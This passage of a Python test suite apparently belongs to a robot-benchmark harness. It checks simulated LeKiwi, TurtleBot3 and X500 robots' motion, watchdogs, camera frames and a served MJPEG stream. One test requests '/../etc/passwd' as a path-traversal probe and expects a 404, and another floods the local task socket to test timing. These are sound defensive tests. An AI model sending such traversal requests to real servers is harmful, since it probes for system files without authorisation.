                                 "trials": [{"case": "tests/fixtures/w01.yaml", "seeds": [0]}],
                                 "solver": {"image": example("turtlebot3"), "command": ["sh", "-c", thinks_on]}}),
                     encoding="utf-8")
    code, out, report = judged([str(short)], tmp_path, capsys)
    assert code == 1 and "FAILED: 0 of 1 lone trials succeeded" in out, out
    assert report.find(".//testcase/failure") is not None, out
    record = json.loads((tmp_path / "run" / "1-w01-turtlebot3-seed0" / "result.json").read_text(encoding="utf-8"))
    assert "the solver was still running 2 s after the trial ended, and was stopped" in record["notes"], record["notes"]
    assert record["agent_wall_s"] < record["limit_s"], (record["agent_wall_s"], record["limit_s"])


@pytest.mark.manual
def test_the_example_that_goes_by_its_senses_finds_the_ball_it_can_see_and_stops_next_to_it(images, tmp_path, capsys):
    """Told only "Find the red ball and stop next to it", on the seed that puts the ball in view from the start."""
    code = main(["run", "rtb/examples/turtlebot3-find/bench.yaml", "--solver", example("turtlebot3-find"), "--out",
                 str(tmp_path / "found")])
    out = capsys.readouterr().out
    assert code == 0 and "Passed: 1 of 1 lone trials succeeded" in out, out
    trial = tmp_path / "found" / "1-h1-find-turtlebot3-seed101"
    result = json.loads((trial / "world" / "result.json").read_text("utf-8"))
    here = case_for(REPO / "cases" / "h1-find.yaml", "turtlebot3")
    assert result["reference_time_s"] == reference_time(here, 101), result  # the world's image has the baselines
    said = (trial / "solver" / "transcript.jsonl").read_text("utf-8")
    report = json.loads(said.strip().splitlines()[-1])
    assert report["closed"] == {"ok": True} and report["did"][-2:] == ["Approaching", "Resting"], report
    assert report["looks"] == 0 and report["fills"] >= 0.26, report


LEKIWI_AGENT = textwrap.dedent("""
    import json, os, subprocess, time
    from lerobot.robots.lekiwi import LeKiwiClient, LeKiwiClientConfig

    robot = LeKiwiClient(LeKiwiClientConfig(remote_ip=os.environ["ROBOT_HOST"]))
    robot.connect()
    first = robot.get_observation()
    arm = {k: v for k, v in first.items() if k.endswith(".pos")}
    forward = {**arm, "x.vel": 0.25, "y.vel": 0.0, "theta.vel": 0.0}

    def observe(seconds, action=None):
        speeds = []
        end = time.monotonic() + seconds
        while (tick := time.monotonic()) < end:
            seen = robot.get_observation()
            speeds.append(float(seen["x.vel"]))
            if action is not None:
                robot.send_action(action)
            time.sleep(max(0, 1 / 30 - (time.monotonic() - tick)))
        return speeds

    driven = observe(1.0, forward)
    silent = observe(1.5)  # keep reading. Only the host's 500 ms watchdog can ask the base to stop.
    robot.disconnect()
    closed = json.loads(subprocess.check_output(["rtb-task", '{"op":"close"}'], text=True))
    print(json.dumps({"start": float(first["x.vel"]), "driven": driven, "silent": silent, "closed": closed}))
""")


@pytest.mark.manual
def test_lekiwis_client_drives_then_host_watchdog_stops_both_wheels_and_body(images, tmp_path):
    """The client has the wheels' own odometry alone; how far the body went is the world's record's to say."""
    seal.build("lekiwi")
    run, result, folder, _ = counted_episode(
        tmp_path, "lekiwi", lambda e: e.run(["python", "-c", LEKIWI_AGENT], timeout_s=120), case=CAMERA_OFF)
    assert run.returncode == 0, run.stderr[-3000:]
    report = json.loads(run.stdout.strip().splitlines()[-1])
    assert report["closed"] == {"ok": True} and result is not None, report
    assert result["plant"]["gate"]["void"] is None, result["plant"]["gate"]
    assert abs(report["start"]) < .02 and max(report["driven"]) > .15, report
    assert report["silent"][0] > .10 and max(map(abs, report["silent"][-5:])) < .02, report
    rows = (folder / "world" / "poses.jsonl").read_text(encoding="utf-8").splitlines()
    x = [row["robot"][0] for row in map(json.loads, rows) if "robot" in row]
    assert .15 < x[-1] - x[0] < .55, x
    assert max(x[-10:]) - min(x[-10:]) < .01, x[-10:]


LEKIWI_CAMERA_AGENT = textwrap.dedent("""
    import json, os, time, subprocess
    import numpy as np
    from lerobot.robots.lekiwi import LeKiwiClient, LeKiwiClientConfig

    def ask(op):
        return json.loads(subprocess.run(["rtb-task", op], capture_output=True, text=True).stdout)

    def blocks(picture, size=40):  # each size x size block's mean, R, G and B
        h, w, _ = picture.shape
        return picture.astype(float).reshape(h // size, size, w // size, size, 3).mean(axis=(1, 3)).round(1)

    robot = LeKiwiClient(LeKiwiClientConfig(remote_ip=os.environ["ROBOT_HOST"]))
    robot.connect()  # LeRobot's own client: returns once the host's first observation is in, with its cameras' frames
    news = {"n": 0, "front": None}
    seen = []  # while the arm moves: each wrist picture new to the client, and the world's time just after it read it

    def step(action=None):
        # A new observation is one whose frames are new arrays: the client returns its last where none came in 15 ms
        obs = robot.get_observation()
        if "front" in obs and "wrist" in obs and obs["front"] is not news["front"]:
            news["n"] += 1
            news["front"] = obs["front"]
            if action is not None:
                t = ask("status")["t"]
                wrist = blocks(obs["wrist"])
                if not seen or float(np.abs(wrist - np.array(seen[-1]["wrist"])).mean()) > 1.0:
                    seen.append({"t": t, "wrist": wrist.tolist()})
        if action is not None:
            robot.send_action(action)
        return obs

    deadline = time.time() + 30
    while news["n"] < 10 and time.time() < deadline:  # the arm at rest
        obs = step()
    cams = [k for k, v in obs.items() if isinstance(v, np.ndarray) and v.ndim == 3]  # the client's names, in its order
    rest = {k: obs[k] for k in ("arm_shoulder_lift.pos", "arm_wrist_flex.pos", *cams)}
    thumb = blocks(rest["front"]).tolist()  # the front picture as the client decoded it: 12 rows of 16 blocks
    # lift the arm and bend its wrist down: the wrist camera turns with the gripper. Slowly, over 3 s, so that each of
    # the camera's frames meanwhile is a picture of its own
    lift = {"arm_shoulder_lift.pos": 40.0, "arm_wrist_flex.pos": 60.0}
    began = time.time()
    deadline = began + 30
    moved, change, f = 0.0, {}, 0.0
    while time.time() < deadline and not (f == 1.0 and news["n"] >= 20 and moved > 30 and change.get("wrist", 0) > 10):
        f = min(1.0, (time.time() - began) / 3.0)
        obs = step({"x.vel": 0.0, "y.vel": 0.0, "theta.vel": 0.0,
                    **{k: rest[k] + (v - rest[k]) * f for k, v in lift.items()}})
        moved = obs["arm_shoulder_lift.pos"] - rest["arm_shoulder_lift.pos"]
        change = {k: round(float(np.abs(obs[k].astype(int) - rest[k].astype(int)).mean()), 1) for k in cams}
    robot.disconnect()
    ask("close")
    print(json.dumps({"seen": seen,
        "n": news["n"], "cams": cams, "dtype": {k: str(rest[k].dtype) for k in cams},
        "shape": {k: list(rest[k].shape) for k in cams},
        "mean": {k: round(float(rest[k].mean()), 1) for k in cams},
        "std": {k: round(float(rest[k].std()), 1) for k in cams},
        "change": change, "moved": round(moved, 1), "thumb": thumb}), flush=True)
""")


def _drawn(folder: Path) -> list[tuple]:
    """A camera's recorded pictures: each one's time and its 40 x 40 blocks' means, as LEKIWI_CAMERA_AGENT takes
    them."""
    out = []
    for row in map(json.loads, (folder / "index.jsonl").read_text(encoding="utf-8").splitlines()):
        rgb = np.asarray(Image.open(folder / row["file"]).convert("RGB"), dtype=float)
        h, w, _ = rgb.shape
        out.append((row["t"], rgb.reshape(h // 40, 40, w // 40, 40, 3).mean(axis=(1, 3))))
    return out


# `status` from FLOODERS connections for FLOOD_S, as fast as each is answered
FLOODERS, FLOOD_S = 8, 5.0
FLOOD = textwrap.dedent("""
    import json, os, socket, threading, time

    flooders, seconds = int(os.environ["FLOODERS"]), float(os.environ["FLOOD_S"])
    answered = [0] * flooders

    def flood(i):
        s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        s.settimeout(30.0)
        s.connect(os.environ["RTB_TASKS"])
        lines, ask = s.makefile("rb"), json.dumps({"op": "status"}).encode() + bytes([10])
        end = time.monotonic() + seconds
        while time.monotonic() < end:
            s.sendall(ask)
            lines.readline()
            answered[i] += 1
        s.close()

    time.sleep(2.0)  # a quiet start, for the world's worst second to be the flood's
    threads = [threading.Thread(target=flood, args=(i,)) for i in range(flooders)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    print(json.dumps({"answered": answered}), flush=True)
""")


@pytest.mark.manual
def test_lekiwis_client_sees_both_cameras_as_the_world_drew_them_and_a_flooded_channel_leaves_the_world_on_time(
        camera_images, tmp_path):
    """LeRobot's own client decodes both cameras' pictures: the world's, in its colours, no older than two of the
    camera's periods when it reads them, and the wrist's changes as the arm bends. Before that a flood of the task
    channel is answered, and makes no second `world_late` and no answer of a tty `answer_missed`."""
    seal.build("lekiwi")
    tries = iter(range(1, 100))

    def once():
        folder = tmp_path / f"try{next(tries)}"
        with seal.Trial(CASE, 0, folder, robot="lekiwi", camera=True, share=BUSY_CLIENT) as episode:
            flooded = episode.run(["python", "-c", FLOOD], env={"FLOODERS": str(FLOODERS), "FLOOD_S": str(FLOOD_S)},
                                  timeout_s=120)
            run = episode.run(["python", "-c", LEKIWI_CAMERA_AGENT], timeout_s=120)
            result = episode.result(wait_s=60)
        assert flooded.returncode == 0, flooded.stderr[-2000:]
        assert run.returncode == 0, run.stderr[-2000:]
        assert result is not None, run.stdout[-2000:]
        gate = result["plant"]["gate"]
        void = result.get("void") or gate["void"]
        if void and void["failure"] not in ("world_late", "answer_missed"):  # those two are the flood's
            raise RunVoid([{**void, "worst": gate["worst"], "case": "w01", "robot": "lekiwi", "seed": 0}])
        return folder / "eyes", episode, flooded, run, result

    eyes, episode, flooded, run, result = until_counted(once)
    assert sum(json.loads(flooded.stdout.strip().splitlines()[-1])["answered"]) >= 100, flooded.stdout
    assert result["plant"]["gate"]["void"] is None, result["plant"]["gate"]
    assert episode.sides["robot"].fragments == 0 and episode.world_exit == 0, episode.world_exit

    report = json.loads(run.stdout.strip().splitlines()[-1])
    assert report["cams"] == ["front", "wrist"] and set(report["dtype"].values()) == {"uint8"}, report
    assert report["shape"] == {"front": [480, 640, 3], "wrist": [640, 480, 3]}, report
    assert report["n"] >= 20, report  # observations keep coming, each with both frames
    for name in ("front", "wrist"):  # the hall's floor, the rug and the jaws: bright, not plain
        assert 40 < report["mean"][name] < 250 and report["std"][name] > 8, report
    assert report["moved"] > 30 and report["change"]["wrist"] > 10, report

    front, wrist = _drawn(eyes / "front"), _drawn(eyes / "wrist")
    rest = np.array(report["thumb"])
    near = min(float(np.abs(d - rest).mean()) for _, d in front)
    swapped = min(float(np.abs(d[..., ::-1] - rest).mean()) for _, d in front)
    assert near < 3.0 and swapped > near + 3.0, (near, swapped)  # 0 to 255 a channel; swapped: red for blue
    ages = []
    for read in report["seen"]:
        ranked = sorted((float(np.abs(d - np.array(read["wrist"])).mean()), t) for t, d in wrist if t <= read["t"])
        if len(ranked) > 1 and ranked[0][0] < 0.5 * ranked[1][0]:  # one frame stands out as the picture
            ages.append(round(read["t"] - ranked[0][1], 3))
    period = 1 / served_hz(case_for(CASE, "lekiwi").robot.options.get("camera"))
    assert len(ages) >= 2 and max(ages) <= 3 * period, (ages, len(report["seen"]))

    camera = result["plant"]["camera"]
    assert camera["frames"] >= 10 and camera["gl"], camera
    assert camera["device"].startswith("gpu:") if gpus.gpus() else camera["device"] == "cpu", camera
    assert len(front) == len(wrist) and abs(len(front) - camera["frames"]) <= 1, camera  # the run keeps every frame


STREAM_AGENT = textwrap.dedent("""
    import hashlib, json, os, subprocess, time, urllib.error, urllib.request

    def ask(op):
        return json.loads(subprocess.run(["rtb-task", json.dumps({"op": op})], capture_output=True, text=True).stdout)

    def get(path):
        try:
            return urllib.request.urlopen(base + path, timeout=3).status
        except urllib.error.HTTPError as e:
            return e.code
        except OSError:
            return None

    base = "http://" + os.environ["ROBOT_HOST"] + ":19860"
    ask("status")  # the first request starts the world's clock
    parts, data, until = [], b"", time.monotonic() + 60
    with urllib.request.urlopen(base + "/stream.mjpeg", timeout=20) as stream:
        while len({p["sha"] for p in parts}) < 5 and time.monotonic() < until:
            data += stream.read1(65536)
            while b"\\xff\\xd9" in data:
                part, data = data.split(b"\\xff\\xd9", 1)
                picture = part[part.index(b"\\xff\\xd8"):] + b"\\xff\\xd9"
                parts.append({"sha": hashlib.sha256(picture).hexdigest(), "t": ask("status")["t"]})
    other = [get(path) for path in ("/", "/result.json", "/../etc/passwd")]
    closed = ask("close")
    print(json.dumps({"parts": parts, "other": other, "closed": closed, "after": get("/snapshot.jpg")}), flush=True)
""")


def test_a_camera_its_world_serves_gives_the_box_the_worlds_own_pictures_and_nothing_after_the_close(
        camera_images, tmp_path):
    """The X500's MJPEG stream: every part is one of the world's recorded pictures, byte for byte, none before the time
    it shows and none older than the one before it. The port gives nothing else."""
    with seal.Trial(CASE, 0, tmp_path / "episode", robot=ROBOT, camera=True, share=TEST_CLIENT) as episode:
        run = episode.run(["python", "-c", STREAM_AGENT], timeout_s=300)
        result = episode.result(wait_s=60)
    assert run.returncode == 0, run.stderr[-3000:]
    said = json.loads(run.stdout.strip().splitlines()[-1])
    frames = tmp_path / "episode" / "eyes" / "front"
    drawn = [(row["t"], hashlib.sha256((frames / row["file"]).read_bytes()).hexdigest())
             for row in map(json.loads, (frames / "index.jsonl").read_text(encoding="utf-8").splitlines())]
    shown = 0.0
    for part in said["parts"]:  # the first recorded picture from the last part's on that is this one
        shown = next((t for t, sha in drawn if t >= shown and sha == part["sha"]), None)
        assert shown is not None and shown <= part["t"], part
    assert len({part["sha"] for part in said["parts"]}) >= 5, len(said["parts"])
    assert said["other"] == [404, 404, 404] and said["closed"] == {"ok": True} and said["after"] != 200, said
    assert result is not None and result["plant"]["camera"]["frames"] >= 5, result and result["plant"]
